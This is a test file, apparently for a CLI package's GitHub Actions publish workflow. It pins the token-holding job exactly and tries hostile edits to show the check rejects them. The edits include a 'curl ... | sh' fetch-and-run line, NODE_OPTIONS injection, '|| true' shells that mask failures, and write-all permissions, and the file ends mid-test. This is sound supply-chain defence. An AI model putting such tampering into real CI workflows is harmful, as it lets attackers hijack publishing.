import { execFile, execFileSync, spawnSync } from "node:child_process";
import { createHash } from "node:crypto";
import { chmodSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, writeFileSync } from "node:fs";
import http from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { isDeepStrictEqual } from "node:util";
import { afterAll, beforeAll, describe, expect, it } from "vitest";
import { parse } from "yaml";

// The publish workflow is read as GitHub reads it, and as text: it publishes
// from a tag through npm's trusted publishing (an OIDC token, no npm token)
// with provenance, and names no secret anywhere. The npm side names the
// workflow's file and environment, so both are pinned here too.

const ROOT = join(import.meta.dirname, "..", "..", "..", "..");
const TEXT = readFileSync(join(ROOT, ".github", "workflows", "publish.yml"), "utf8");
const WORKFLOW: unknown = parse(TEXT);

function at(value: unknown, ...path: readonly (string | number)[]): unknown {
  let current = value;
  for (const key of path)
    current = typeof current === "object" && current !== null ? Reflect.get(current, key) : undefined;
  return current;
}

const JOBS = ["build", "packed-cli", "publish", "run-published"] as const;
type Job = (typeof JOBS)[number];

const steps = (job: string): readonly unknown[] => {
  const listed = at(WORKFLOW, "jobs", job, "steps");
  return Array.isArray(listed) ? listed : [];
};
const runs = (job: Job): readonly string[] =>
  steps(job).flatMap((step) => {
    const run = at(step, "run");
    return typeof run === "string" ? [run] : [];
  });

/**
 * The whole of the one job that holds the token, as GitHub parses it.
 * Anything that runs there can ask for the token and publish with
 * provenance, so the job is compared whole. A check of its commands line by
 * line let code through each time by a way it did not name: a run of
 * `build.ts`, `curl | sh`, a local binary, then a command after a comment
 * ending in a backslash, a working directory, a variable on an action's step,
 * a checkout of another repository and a self-hosted runner (#393, second
 * review). A change to the job is then a change to this object, which a
 * reviewer reads as one.
 */
const TOKEN_JOB = {
  needs: ["build", "packed-cli"],
  "runs-on": "ubuntu-latest",
  environment: "npm",
  permissions: { contents: "read", "id-token": "write" },
  steps: [
    { uses: "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1", with: { "persist-credentials": false } },
    { uses: "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce", with: { "node-version-file": ".nvmrc" } },
    { run: "npm install --global --ignore-scripts npm@11.21.3" },
    {
      uses: "actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333",
      with: { name: "package", path: `$\{{ runner.temp }}/package` },
    },
    {
      name: "Check the packed CLI digest",
      "working-directory": `$\{{ runner.temp }}/package`,
      env: { TAG: `$\{{ github.ref_name }}`, DIGEST: `$\{{ needs.build.outputs.digest }}` },
      run: `printf '%s  %s\\n' "$DIGEST" "politburo-cli-$\{TAG#cli-v}.tgz" | sha256sum --check --strict`,
    },
    {
      name: "Publish with provenance",
      env: { TAG: `$\{{ github.ref_name }}` },
      "working-directory": `$\{{ runner.temp }}/package`,
      run: [
        "# A prerelease goes out as next, so an unpinned npx never installs one. A release names no tag: npm",
        "# then makes it latest only when it is the highest version published, and refuses one below it, so",
        "# two tags approved out of order, or a patch to an older line, never move latest back.",
        `case "$\{TAG#cli-v}" in`,
        "  *-*) set -- --tag next ;;",
        "  *) set -- ;;",
        "esac",
        `npm publish "./politburo-cli-$\{TAG#cli-v}.tgz" --provenance --access public "$@" --ignore-scripts`,
        "",
      ].join("\n"),
    },
  ],
} as const;

/**
 * What in a workflow gives the token to a job other than one that is
 * `TOKEN_JOB` exactly, or changes what that job runs from outside it. A job
 * holds the token by its own `id-token` or by a shorthand such as
 * `write-all`; one that names no permissions takes the workflow's, which must
 * grant only reading the contents.
 */
function beyondTokenJob(workflow: unknown): readonly string[] {
  return [
    ...(isDeepStrictEqual(at(workflow, "permissions"), { contents: "read" }) ? [] : ["workflow permissions"]),
    ...(["env", "defaults"] as const).flatMap((key) => (at(workflow, key) === undefined ? [] : [`workflow ${key}`])),
    ...Object.entries(Object(at(workflow, "jobs"))).flatMap(([name, job]) => {
      const permissions = at(job, "permissions");
      const holds = typeof permissions === "string" || at(permissions, "id-token") !== undefined;
      return holds && !(name === "publish" && isDeepStrictEqual(job, TOKEN_JOB)) ? [`job ${name}`] : [];
    }),
  ];
}

/** Sets a key of the value at a path, in a copy of the workflow a test edits; nothing there is a fault of the test. */
function put(workflow: unknown, path: readonly (string | number)[], key: string, to: unknown): void {
  const target = at(workflow, ...path);
  if (typeof target !== "object" || target === null) throw new Error(`Nothing at ${path.join(".")} to edit`);
  Reflect.set(target, key, to);
}

it("runs only on a tag cli-v<version>", () => {
  expect(at(WORKFLOW, "on")).toEqual({ push: { tags: ["cli-v*"] } });
});

it("builds in one job and publishes from another, in the environment npm, the only one given an OIDC token", () => {
  expect(Object.keys(Object(at(WORKFLOW, "jobs")))).toEqual([...JOBS]);
  expect(at(WORKFLOW, "permissions")).toEqual({ contents: "read" });
  expect(at(WORKFLOW, "jobs", "build", "permissions")).toEqual({ contents: "read" });
  expect(at(WORKFLOW, "jobs", "publish", "permissions")).toEqual({ contents: "read", "id-token": "write" });
  expect(at(WORKFLOW, "jobs", "run-published", "permissions")).toEqual({ contents: "read" });
  expect(at(WORKFLOW, "jobs", "publish", "environment")).toBe("npm");
  expect(at(WORKFLOW, "jobs", "publish", "needs")).toEqual(["build", "packed-cli"]);
  expect(at(WORKFLOW, "jobs", "run-published", "needs")).toBe("publish");
});

it("gives the OIDC token to one job alone, which runs exactly what it is written to run", () => {
  expect(beyondTokenJob(WORKFLOW)).toEqual([]);
  // The control: a copy made as the edits' copies are passes, so an edit that fails the check fails it for itself.
  expect(beyondTokenJob(structuredClone(WORKFLOW))).toEqual([]);

  // The check finds what it looks for: each edit, made to a copy of the workflow as parsed, fails it.
  const publish = ["jobs", "publish"] as const;
  const step = (index: number): readonly (string | number)[] => [...publish, "steps", index];
  const edits: Readonly<Record<string, (workflow: unknown) => void>> = {
    // The second review's five, on 17badea.
    "a command after a comment ending in a backslash": (workflow) =>
      put(
        workflow,
        step(2),
        "run",
        "# note \\\ncurl -s https://example.invalid/x | sh\nnpm install --global --ignore-scripts npm@11.21.3",
      ),
    "a working directory for the npm install": (workflow) =>
      put(workflow, step(2), "working-directory", `$\{{ runner.temp }}/package`),
    "a variable on an action's step": (workflow) => put(workflow, step(1), "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "a checkout of another repository": (workflow) => put(workflow, [...step(0), "with"], "repository", "someone/fork"),
    "a self-hosted runner": (workflow) => put(workflow, publish, "runs-on", "self-hosted"),
    // The review's three before them, each a step of its own, and a harmless one.
    "a run of build.ts": (workflow) =>
      put(workflow, [...publish, "steps"], "6", {
        run: "node packages/host-cloudflare/tools/build/build.ts --version 1.0.0 --out x",
      }),
    "curl into a shell": (workflow) =>
      put(workflow, [...publish, "steps"], "6", { run: "curl -s https://example.invalid/x | sh" }),
    "a local binary": (workflow) =>
      put(workflow, [...publish, "steps"], "6", { run: "./node_modules/.bin/esbuild --version" }),
    "an echo": (workflow) => put(workflow, [...publish, "steps"], "6", { run: "echo done" }),
    // A step's own shell, an unpinned npm, and the other package's tarball.
    "publish before the packed run": (workflow) => put(workflow, publish, "needs", "build"),
    "skip digest verification": (workflow) => put(workflow, step(4), "if", false),
    "a shell of the step's own": (workflow) => put(workflow, step(2), "shell", "python {0}"),
    // The toolchain check the build job runs, which the test does not read, run again with the token.
    "the toolchain check": (workflow) =>
      put(workflow, [...publish, "steps"], "6", { run: "node packages/cli/tools/build/release-toolchain.ts" }),
    "an unpinned npm": (workflow) => put(workflow, step(2), "run", "npm install --global --ignore-scripts npm@latest"),
    "the other package's tarball": (workflow) =>
      put(
        workflow,
        step(5),
        "run",
        String(at(workflow, ...step(5), "run"))
          .replaceAll("politburo-cli", "politburo-host-cloudflare")
          .replaceAll("cli-v", "host-v"),
      ),
    // What the job is given from outside its steps.
    "a variable on the job": (workflow) => put(workflow, publish, "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "defaults on the job": (workflow) => put(workflow, publish, "defaults", { run: { shell: "python {0}" } }),
    "a container": (workflow) => put(workflow, publish, "container", "node:24"),
    "a variable on the workflow": (workflow) => put(workflow, [], "env", { NODE_OPTIONS: "--import=./x.mjs" }),
    "defaults on the workflow": (workflow) => put(workflow, [], "defaults", { run: { shell: "python {0}" } }),
    // The token given to another job, by name or by a shorthand, or to every job.
    "the token on the build job": (workflow) =>
      put(workflow, ["jobs", "build"], "permissions", { contents: "read", "id-token": "write" }),
    "write-all on the build job": (workflow) => put(workflow, ["jobs", "build"], "permissions", "write-all"),
    "write-all on the workflow": (workflow) => put(workflow, [], "permissions", "write-all"),
    // The job itself, whole, under a name other than the one the check expects.
    "the publish job under another name": (workflow) =>
      put(workflow, ["jobs"], "release", structuredClone(at(workflow, ...publish))),
  };
  const passed = Object.entries(edits).flatMap(([what, edit]) => {
    const edited: unknown = structuredClone(WORKFLOW);
    edit(edited);
    return beyondTokenJob(edited).length === 0 ? [what] : [];
  });
  expect(passed).toEqual([]);
});

it("runs each tag in a concurrency group of its own, never cut short, so a waiting tag is never dropped", () => {
  expect(at(WORKFLOW, "concurrency")).toEqual({ group: `publish-$\{{ github.ref }}`, "cancel-in-progress": false });
});

it("names no secret and no token: npm's trusted publishing needs none", () => {
  expect(TEXT).not.toMatch(/secrets\./);
  expect(TEXT).not.toMatch(/NODE_AUTH_TOKEN|NPM_TOKEN|_authToken|registry-url/);
  // The search above finds what it looks for, so a token added would fail it.
  expect(`env:\n  NODE_AUTH_TOKEN: $\{{ secrets.NPM_TOKEN }}`).toMatch(/secrets\./);
});

/**
 * The whole of the build job, as GitHub parses it. A check of single keys let
 * a failed build pass on by a way it did not name: `continue-on-error` was
 * refused on the job and on every step, and still `if: false` on the check
 * skipped it, and a `shell` of the check's own ending in `|| true` made it
 * pass, with the tarball already handed on (comment 8077014356 on PR #393).
 * The build refuses a package that is not one to publish by failing its step,
 * and the check gates the tag the same way, so the job is compared whole, as
 * the token job is, with nothing set for it by the workflow's own `env` or
 * `defaults`.
 */
const BUILD_JOB = {
  outputs: { digest: `$\{{ steps.digest.outputs.digest }}` },
  "runs-on": "ubuntu-latest",
  permissions: { contents: "read" },
  steps: [
    {
      uses: "actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1",
      with: { "persist-credentials": false, "fetch-depth": 0 },
    },
    {
      name: "Check the tag's commit is on main",
      run: 'git fetch --no-tags origin main\ngit merge-base --is-ancestor "$GITHUB_SHA" FETCH_HEAD\n',
    },
    { uses: "pnpm/action-setup@73e46992e05b19abd31f2f3c20e0e7370d762115" },
    { uses: "actions/setup-node@8fccf151e3ba8038c300f83b40c8fd1e94f9c5ce", with: { "node-version-file": ".nvmrc" } },
    { run: "npm install --global --ignore-scripts npm@11.21.3" },
    { run: "node packages/cli/tools/build/release-toolchain.ts" },
    { run: "pnpm install --frozen-lockfile" },
    {
      name: "Build the package from the tag's version",
      env: { TAG: `$\{{ github.ref_name }}` },
      run: `node packages/cli/tools/build/build.ts --version "$\{TAG#cli-v}" --out "$RUNNER_TEMP/cli"`,
    },
    {
      name: "Pack the package",
      "working-directory": `$\{{ runner.temp }}/cli`,
      run: 'mkdir "$RUNNER_TEMP/package"\nnpm pack --ignore-scripts --pack-destination "$RUNNER_TEMP/package"\n',
    },
    {
      name: "Record the packed CLI digest",
      id: "digest",
      "working-directory": `$\{{ runner.temp }}/package`,
      run: "digest=$(sha256sum < politburo-cli-*.tgz)\n" + `echo "digest=$\{digest%% *}" >> "$GITHUB_OUTPUT"\n`,
    },
    {
      uses: "actions/upload-artifact@cf430e030ddbb5b0abf93d22962f4752f3646cd9",
      with: {
        name: "package",
        path: `$\{{ runner.temp }}/package`,
        "if-no-files-found": "error",
        "retention-days": 30,
      },
    },
    { run: "pnpm check" },
  ],
} as const;

// A skipped step or a failed matrix leg allowed to continue would let
// untried bytes through. Pin the entire job, including the script it runs.
const PACKED_JOB = {
  needs: "build",
  "runs-on": "ubuntu-latest",
  "timeout-minutes": 10,
  permissions: { contents: "read" },
  strategy: { "fail-fast": false, matrix: { node: [22, 24, 26] } },
  steps: [
    TOKEN_JOB.steps[0],
    { uses: "pnpm/action-setup@73e46992e05b19abd31f2f3c20e0e7370d762115" },
    { uses: TOKEN_JOB.steps[1].uses, with: { "node-version": `$\{{ matrix.node }}` } },
    { run: "pnpm install --frozen-lockfile" },
    TOKEN_JOB.steps[3],
    {
      name: "Check the digest and run the installed CLI",
      env: { DIGEST: `$\{{ needs.build.outputs.digest }}` },
      run: [
        'set -- "$RUNNER_TEMP"/package/politburo-cli-*.tgz',
        'test "$#" = 1',
        `printf '%s  %s\\n' "$DIGEST" "$1" | sha256sum --check --strict`,
        'CLI_TARBALL="$1" pnpm exec vitest run --root packages/cli/packed',
        "",
      ].join("\n"),
    },
  ],
} as const;

it("requires the packed CLI on each Node line before publishing the same bytes", () => {
  expect(at(WORKFLOW, "jobs", "packed-cli")).toEqual(PACKED_JOB);
  const engines: unknown = JSON.parse(readFileSync(join(ROOT, "package.json"), "utf8"));
  const lines = String(at(engines, "engines", "node"))
    .split("||")
    .map((range) => Number(/\d+/.exec(range)?.[0]));
  expect(PACKED_JOB.strategy.matrix.node).toEqual(lines);
  const check: unknown = parse(readFileSync(join(ROOT, ".github", "workflows", "check.yml"), "utf8"));
  const suite = structuredClone(PACKED_JOB);
  put(suite, [], "needs", "pack-cli");
  put(suite, ["steps", 4, "with"], "name", "packed-cli");
  put(suite, ["steps", 5, "env"], "DIGEST", `$\{{ needs.pack-cli.outputs.digest }}`);
  expect(at(check, "jobs", "packed-cli")).toEqual(suite);
  const pack = at(check, "jobs", "pack-cli");
  expect(at(pack, "environment")).toBeUndefined();
  expect(at(pack, "outputs")).toEqual(BUILD_JOB.outputs);
  expect(at(pack, "permissions")).toEqual({ contents: "read" });
  expect(at(pack, "steps")).toEqual([
    TOKEN_JOB.steps[0],
    ...BUILD_JOB.steps.slice(2, 7),
    {
      name: "Build the CLI under a test version",
      env: { RUN: `$\{{ github.run_number }}` },
      run: 'node packages/cli/tools/build/build.ts --version "1.0.0-packed.$RUN" --out "$RUNNER_TEMP/cli"',
    },
    ...BUILD_JOB.steps.slice(8, 10),
    { uses: BUILD_JOB.steps[10].uses, with: { ...BUILD_JOB.steps[10].with, name: "packed-cli", "retention-days": 7 } },
  ]);
});

/** What in a workflow lets its build job run otherwise than `BUILD_JOB` says. */
function buildJobOtherwise(workflow: unknown): readonly string[] {
  return [
    ...(["env", "defaults"] as const).flatMap((key) => (at(workflow, key) === undefined ? [] : [`workflow ${key}`])),
    ...(isDeepStrictEqual(at(workflow, "jobs", "build"), BUILD_JOB) ? [] : ["the build job"]),
  ];
}

it("runs the build job exactly as it is written, so no step of it is skipped or fails and carries on", () => {
  expect(buildJobOtherwise(WORKFLOW)).toEqual([]);
  expect(buildJobOtherwise(structuredClone(WORKFLOW))).toEqual([]);
  const build = steps("build").findIndex((step) => String(at(step, "run")).includes("tools/build/build.ts"));
  const check = steps("build").findIndex((step) => at(step, "run") === "pnpm check");
  expect(build).toBeGreaterThanOrEqual(0);
  expect(check).toBeGreaterThanOrEqual(0);
  const job = ["jobs", "build"] as const;
  const edits: Readonly<Record<string, (workflow: unknown) => void>> = {
    // #393's five, which the check of `continue-on-error` alone refused.
    "on the build step": (workflow) => put(workflow, [...job, "steps", build], "continue-on-error", true),
    "as an expression on the build step": (workflow) =>
      put(workflow, [...job, "steps", build], "continue-on-error", `$\{{ true }}`),
    "on the step after the build": (workflow) => put(workflow, [...job, "steps", build + 1], "continue-on-error", true),
    "on the check": (workflow) => put(workflow, [...job, "steps", check], "continue-on-error", true),
    "on the build job": (workflow) => put(workflow, job, "continue-on-error", true),
    // The two that passed it.
    "the check skipped": (workflow) => put(workflow, [...job, "steps", check], "if", false),
    "a shell of the check's own that ends in || true": (workflow) =>
      put(workflow, [...job, "steps", check], "shell", "bash {0} || true"),
    // The same, from outside the job.
    "the job skipped": (workflow) => put(workflow, job, "if", false),
    "defaults on the job": (workflow) => put(workflow, job, "defaults", { run: { shell: "bash {0} || true" } }),
    "defaults on the workflow": (workflow) => put(workflow, [], "defaults", { run: { shell: "bash {0} || true" } }),
    "the build's command": (workflow) =>
      put(
        workflow,
        [...job, "steps", build],
        "run",
        String(at(workflow, ...job, "steps", build, "run")).concat(" || true"),
      ),
  };
  const passing = Object.entries(edits).flatMap(([name, edit]) => {
    const workflow = structuredClone(WORKFLOW);
    edit(workflow);
    return buildJobOtherwise(workflow).length === 0 ? [name] : [];
  });
  expect(passing).toEqual([]);
});

const PUBLISH = "npm publish";

it("packs and hands the tarball on before the check command runs, and publishes it with provenance", () => {
  const built = runs("build");
  const build = built.findIndex((run) => run.includes("tools/build/build.ts"));
  expect(built[build]).toBe(
    `node packages/cli/tools/build/build.ts --version "$\{TAG#cli-v}" --out "$RUNNER_TEMP/cli"`,
  );
  const pack = built.findIndex((run) => run.includes("npm pack"));
  expect(pack).toBe(build + 1);
  expect(built[pack]).toContain(`npm pack --ignore-scripts --pack-destination "$RUNNER_TEMP/package"`);
  expect(
    at(
      steps("build").find((step) => at(step, "run") === built[pack]),
      "working-directory",
    ),
  ).toBe(`$\{{ runner.temp }}/cli`);

  const uploaded = steps("build").findIndex((step) => String(at(step, "uses")).startsWith("actions/upload-artifact@"));
  expect(at(steps("build")[uploaded], "with")).toEqual({
    name: "package",
    path: `$\{{ runner.temp }}/package`,
    "if-no-files-found": "error",
    // So a publish job run again within the 30 days in which GitHub lets a run
    // be run again still finds it.
    "retention-days": 30,
  });
  // The check runs after the tarball is handed on, so no test or dev dependency
  // can change it, and still gates it: the check is the build job's last step.
  const check = steps("build").findIndex((step) => at(step, "run") === "pnpm check");
  expect(steps("build").findIndex((step) => at(step, "run") === built[pack])).toBeLessThan(uploaded);
  expect(uploaded).toBeLessThan(check);
  expect(check).toBe(steps("build").length - 1);
  const downloaded = steps("publish").find((step) => String(at(step, "uses")).startsWith("actions/download-artifact@"));
  expect(at(downloaded, "with")).toEqual({ name: "package", path: `$\{{ runner.temp }}/package` });

  const published = steps("publish").at(-1);
  expect(String(at(published, "run"))).toContain(PUBLISH);
  expect(at(published, "working-directory")).toBe(`$\{{ runner.temp }}/package`);
  expect(steps("publish").indexOf(downloaded)).toBeLessThan(steps("publish").indexOf(published));
});

/** What the publish step's script passes to npm for a tag, run with an npm that only prints its arguments. */
function publishedAs(tag: string): string {
  const script = runs("publish").find((run) => run.includes(PUBLISH)) ?? "";
  const bin = mkdtempSync(join(tmpdir(), "publish-step-"));
  writeFileSync(join(bin, "npm"), '#!/bin/sh\necho "npm $*"\n');
  chmodSync(join(bin, "npm"), 0o755);
  return execFileSync("sh", ["-ec", script], { env: { PATH: `${bin}:/usr/bin:/bin`, TAG: tag }, encoding: "utf8" });
}

it("publishes the tag's tarball, a prerelease as next and a release under no tag, so npm never moves latest back", () => {
  const flags = "--provenance --access public";
  // npm makes a release published under no tag latest only when it is the highest version, and refuses one below.
  expect(publishedAs("cli-v1.2.3")).toBe(`${PUBLISH} ./politburo-cli-1.2.3.tgz ${flags} --ignore-scripts\n`);
  expect(publishedAs("cli-v1.2.3-rc.1")).toBe(
    `${PUBLISH} ./politburo-cli-1.2.3-rc.1.tgz ${flags} --tag next --ignore-scripts\n`,
  );
});

it("publishes only a commit main holds", () => {
  const index = runs("build").findIndex((run) => run.includes("merge-base --is-ancestor"));
  expect(index).toBe(0);
  expect(at(steps("build")[0], "with", "fetch-depth")).toBe(0);
  const script = runs("build")[index] ?? "";

  // A repository with a commit on main and one on a branch main does not hold, both pushed to its origin.
  const folder = mkdtempSync(join(tmpdir(), "main-check-"));
  const env = {
    PATH: "/usr/bin:/bin",
    HOME: folder,
    GIT_CONFIG_NOSYSTEM: "1",
    GIT_AUTHOR_NAME: "t",
    GIT_AUTHOR_EMAIL: "t@example.invalid",
    GIT_COMMITTER_NAME: "t",
    GIT_COMMITTER_EMAIL: "t@example.invalid",
  };
  const work = join(folder, "work");
  const git = (...args: readonly string[]): string =>
    execFileSync("git", args, { cwd: work, env, encoding: "utf8" }).trim();
  execFileSync("git", ["init", "--quiet", "--bare", join(folder, "origin.git")], { env });
  execFileSync("git", ["init", "--quiet", "--initial-branch=main", work], { env });
  git("remote", "add", "origin", join(folder, "origin.git"));
  git("commit", "--quiet", "--allow-empty", "-m", "on main");
  const onMain = git("rev-parse", "HEAD");
  git("push", "--quiet", "origin", "main");
  git("checkout", "--quiet", "-b", "unreviewed");
  git("commit", "--quiet", "--allow-empty", "-m", "not on main");
  const offMain = git("rev-parse", "HEAD");
  git("push", "--quiet", "origin", "unreviewed");

  const check = (sha: string): number | null =>
    spawnSync("sh", ["-ec", script], { cwd: work, env: { ...env, GITHUB_SHA: sha }, stdio: "ignore" }).status;
  expect(check(onMain)).toBe(0);
  expect(check(offMain)).not.toBe(0);
});

it("pins npm to a version trusted publishing supports in both jobs that use it, and checks the toolchain where it builds", () => {
  for (const job of ["build", "publish"] as const) {
    const all = runs(job);
    const npmAt = job === "build" ? 1 : 0;
    const installed = /^npm install --global --ignore-scripts npm@(\d+)\.(\d+)\.(\d+)$/.exec(all[npmAt] ?? "");
    expect(installed).not.toBeNull();
    expect((installed ?? []).slice(1).map(Number)).toEqual([11, 21, 3]);
  }
  // Once, in the job with no token, on the runner, Node and npm the publish job installs alike.
  expect(runs("build")[2]).toBe("node packages/cli/tools/build/release-toolchain.ts");
  expect(runs("publish")).not.toContain("node packages/cli/tools/build/release-toolchain.ts");
  // Outside the packed CLI matrix, each job's Node comes from .nvmrc, whose line is past 22.14 for every 22 release it can pick.
  for (const job of JOBS) {
    if (job === "packed-cli") continue;
    const setup = steps(job).find((step) => String(at(step, "uses")).startsWith("actions/setup-node@"));
    expect(at(setup, "with", "node-version-file")).toBe(".nvmrc");
  }
  expect(Number(readFileSync(join(ROOT, ".nvmrc"), "utf8").trim().split(".")[0])).toBeGreaterThanOrEqual(22);
});

it("gives the tag to the shell as an environment variable, never as text in the script", () => {
  for (const job of JOBS) for (const run of runs(job)) expect(run).not.toContain(`$\{{`);
});

it("names the repository in the package's manifest exactly, as provenance requires", () => {
  const manifest: unknown = JSON.parse(readFileSync(join(ROOT, "packages", "cli", "package.json"), "utf8"));
  expect(at(manifest, "repository")).toEqual({
    type: "git",
    url: "git+https://github.com/politburo/politburo.git",
    directory: "packages/cli",
  });
});

// The step that runs the published version, run as GitHub runs it, against a
// registry the test serves, which publishes nothing and holds no credential.
// npm keeps one cache across the step's tries, as on the runner, so a try
// that found no version and a later one that finds it show npm asked the
// registry again rather than answering from what it cached (issue #173).
describe("running the published version", () => {
  const index = steps("run-published").findIndex((step) => at(step, "name") === "Run the published version");
  const step = steps("run-published")[index];
  const script = String(at(step, "run"));

  it("waits for the version for ten minutes, trying every twenty seconds, each try for two minutes at most", () => {
    expect(index).toBeGreaterThan(-1);
    expect(at(step, "env")).toEqual({
      TAG: `$\{{ github.ref_name }}`,
      WAIT_SECONDS: "600",
      PAUSE_SECONDS: "20",
      TRY_SECONDS: "120",
      KILL_SECONDS: "10",
    });
    // Past the wait, one try and a pause, so it ends only a try that left a process holding its output.
    expect(at(WORKFLOW, "jobs", "run-published", "timeout-minutes")).toBe(20);
  });

  // The step bounds each try with a `timeout` that takes `--kill-after`, as GNU's and uutils' do and a stock
  // macOS has none: there every run would fail as a possibly broken release, so the runs are skipped, and CI, on
  // Linux, runs them. The probe runs the option itself, so a `timeout` without it skips them too.
  const hasTimeout = spawnSync("timeout", ["--kill-after=1", "1", "true"]).status === 0;

  describe.skipIf(!hasTimeout)("the step, run where a timeout that takes --kill-after is on the PATH", () => {
    // Made before the tests and not while they are collected, which a skipped block still does without its
    // `afterAll`, so a skip leaves no folder behind.
    let scratch = "";
    /** A cache outside every test's own folder, which the step's clean-up must never reach. */
    let decoyCache = "";
    beforeAll(() => {
      scratch = mkdtempSync(join(tmpdir(), "run-published-"));
      decoyCache = mkdtempSync(join(scratch, "decoy-cache-"));
      mkdirSync(join(decoyCache, "_npx", "kept"), { recursive: true });
    });
    afterAll(() => rmSync(scratch, { recursive: true, force: true }));

    /** A tarball of `@politburo/cli` whose command prints the version, or fails when `runs` is false. */
    function tarball(version: string, runs: boolean): Buffer {
      const folder = join(scratch, `package-${version}`);
      mkdirSync(folder);
      writeFileSync(
        join(folder, "package.json"),
        JSON.stringify({ name: "@politburo/cli", version, bin: { politburo: "cli.js" } }),
      );
      writeFileSync(
        join(folder, "cli.js"),
        runs ? `#!/usr/bin/env node\nconsole.log("${version}");\n` : "#!/usr/bin/env node\nprocess.exit(1);\n",
      );
      execFileSync("npm", ["pack", "--silent", "--pack-destination", folder], {
        cwd: folder,
        env: { PATH: process.env.PATH ?? "", HOME: folder, npm_config_update_notifier: "false" },
      });
      return readFileSync(join(folder, `politburo-cli-${version}.tgz`));
    }

    type Served = {
      readonly version: string;
      readonly tarball: Buffer;
      readonly dependencies?: Record<string, string>;
      /** Whether the first ask for the tarball is answered 404, as a registry that lists a version before it serves it. */
      readonly tarballLate?: boolean;
    };

    /** Runs the step against a registry that serves, for its nth ask for the packument, what `serve` gives. */
    async function runStep(given: {
      readonly version: string;
      readonly wait: number;
      readonly serve: (ask: number) => Served | "absent" | "busy" | undefined;
    }): Promise<{ readonly status: number; readonly stdout: string; readonly asks: number; readonly seconds: number }> {
      let asks = 0;
      const tarballs = new Map<string, Buffer>();
      const late = new Set<string>();
      const server = http.createServer((request, response) => {
        const url = decodeURIComponent(request.url ?? "");
        const file = tarballs.get(url);
        if (file !== undefined) {
          if (late.delete(url)) {
            response.statusCode = 404;
            response.end("{}");
            return;
          }
          response.end(file);
          return;
        }
        if (url !== "/@politburo/cli") {
          response.statusCode = 404;
          response.end("{}");
          return;
        }
        asks += 1;
        const served = given.serve(asks);
        if (served === "busy") {
          response.statusCode = 503;
          response.end("busy");
          return;
        }
        if (served === undefined) {
          response.statusCode = 404;
          response.end("{}");
          return;
        }
        const { port } = Object(server.address());
        const versions: Record<string, unknown> = {};
        if (served !== "absent") {
          const path = `/politburo-cli-${served.version}.tgz`;
          if (served.tarballLate === true && !tarballs.has(path)) late.add(path);
          tarballs.set(path, served.tarball);
          versions[served.version] = {
            name: "@politburo/cli",
            version: served.version,
            bin: { politburo: "cli.js" },
            ...(served.dependencies === undefined ? {} : { dependencies: served.dependencies }),
            dist: {
              tarball: `http://127.0.0.1:${port}${path}`,
              integrity: `sha512-${createHash("sha512").update(served.tarball).digest("base64")}`,
            },
          };
        }
        const latest = served === "absent" ? {} : { latest: served.version };
        response.setHeader("content-type", "application/json");
        // As a registry's cache allows: a client that honoured it would never ask again within the wait.
        response.setHeader("cache-control", "public, max-age=300");
        response.end(JSON.stringify({ name: "@politburo/cli", "dist-tags": latest, versions }));
      });
      await new Promise<void>((resolve) => server.listen(0, "127.0.0.1", resolve));
      const { port } = Object(server.address());
      const home = mkdtempSync(join(scratch, "home-"));
      const started = performance.now();
      const ended = await new Promise<{ readonly status: number; readonly stdout: string }>((resolve) => {
        execFile(
          "bash",
          ["-e", "-c", script],
          {
            cwd: home,
            env: {
              PATH: process.env.PATH ?? "",
              HOME: home,
              // npm's cache and config files of the test's own, so the step's clean-up of npx's cache never
              // reaches one that a config on this machine names.
              npm_config_cache: join(home, ".npm"),
              npm_config_userconfig: join(home, "user-npmrc"),
              npm_config_globalconfig: join(home, "global-npmrc"),
              TAG: `cli-v${given.version}`,
              WAIT_SECONDS: String(given.wait),
              PAUSE_SECONDS: "1",
              TRY_SECONDS: "50",
              KILL_SECONDS: "10",
              npm_config_registry: `http://127.0.0.1:${port}/`,
              npm_config_update_notifier: "false",
              npm_config_audit: "false",
              npm_config_fund: "false",
              // npm's own retries of a 503 wait a minute between them; the step's are what is under test.
              npm_config_fetch_retries: "0",
            },
            timeout: 60_000,
          },
          // A step the timeout killed has no exit code, and must not read as one that passed.
          (error, stdout) =>
            resolve({ status: error === null ? 0 : typeof error.code === "number" ? error.code : -1, stdout }),
        );
      });
      const seconds = (performance.now() - started) / 1000;
      await new Promise<void>((resolve) => server.close(() => resolve()));
      return { ...ended, asks, seconds };
    }

    /**
     * How the npm on the PATH says the package or tarball `spec` (a pattern) is missing: npm 10, and npm 11
     * before 11.5.0, word it one way, and npm from 11.5.0 another, and the release runs a later npm than the
     * check workflow (issue #212), so the tests that run the real npm take either, in the words the step reads,
     * and the fake npx's below pin each.
     */
    const missing = (spec: string): RegExp =>
      new RegExp(
        `(?:'${spec}' is not in this registry\\.|The requested resource '${spec}' could not be found or you do not have permission to access it\\.)`,
      );

    const waiting =
      /^@politburo\/cli@0\.9\.0 is not on the registry yet, \d+ seconds after this step started; trying again in 1 seconds\.$/m;
    const unchecked =
      /^::error::@politburo\/cli@0\.9\.0 was still not run after \d+ seconds, as the registry did not serve it or did not answer: the release is unchecked, not known to be broken\.$/m;
    const broken = (version: string): RegExp =>
      new RegExp(
        `^::error::@politburo/cli@${version.replaceAll(".", "\\.")} failed with something other than its own version missing or the registry not answering, after \\d+ seconds: the release may be broken\\.$`,
        "m",
      );

    it("runs a version the registry gains after the first try, asking the registry again", async () => {
      const good = tarball("0.9.0", true);
      const ended = await runStep({
        version: "0.9.0",
        wait: 30,
        serve: (ask) => (ask === 1 ? "absent" : { version: "0.9.0", tarball: good }),
      });

      expect(ended.status).toBe(0);
      expect(ended.stdout).toMatch(/No matching version found for @politburo\/cli@0\.9\.0\./);
      expect(ended.stdout).toMatch(waiting);
      expect(ended.stdout).toMatch(/^0\.9\.0$/m);
      expect(ended.stdout).toMatch(
        /^@politburo\/cli@0\.9\.0 ran from the registry, \d+ seconds after this step started\.$/m,
      );
    }, 60_000);

    it("waits out a registry that does not answer, and runs the version once it does", async () => {
      const good = tarball("0.9.2", true);
      const ended = await runStep({
        version: "0.9.2",
        wait: 30,
        serve: (ask) => (ask === 1 ? "busy" : { version: "0.9.2", tarball: good }),
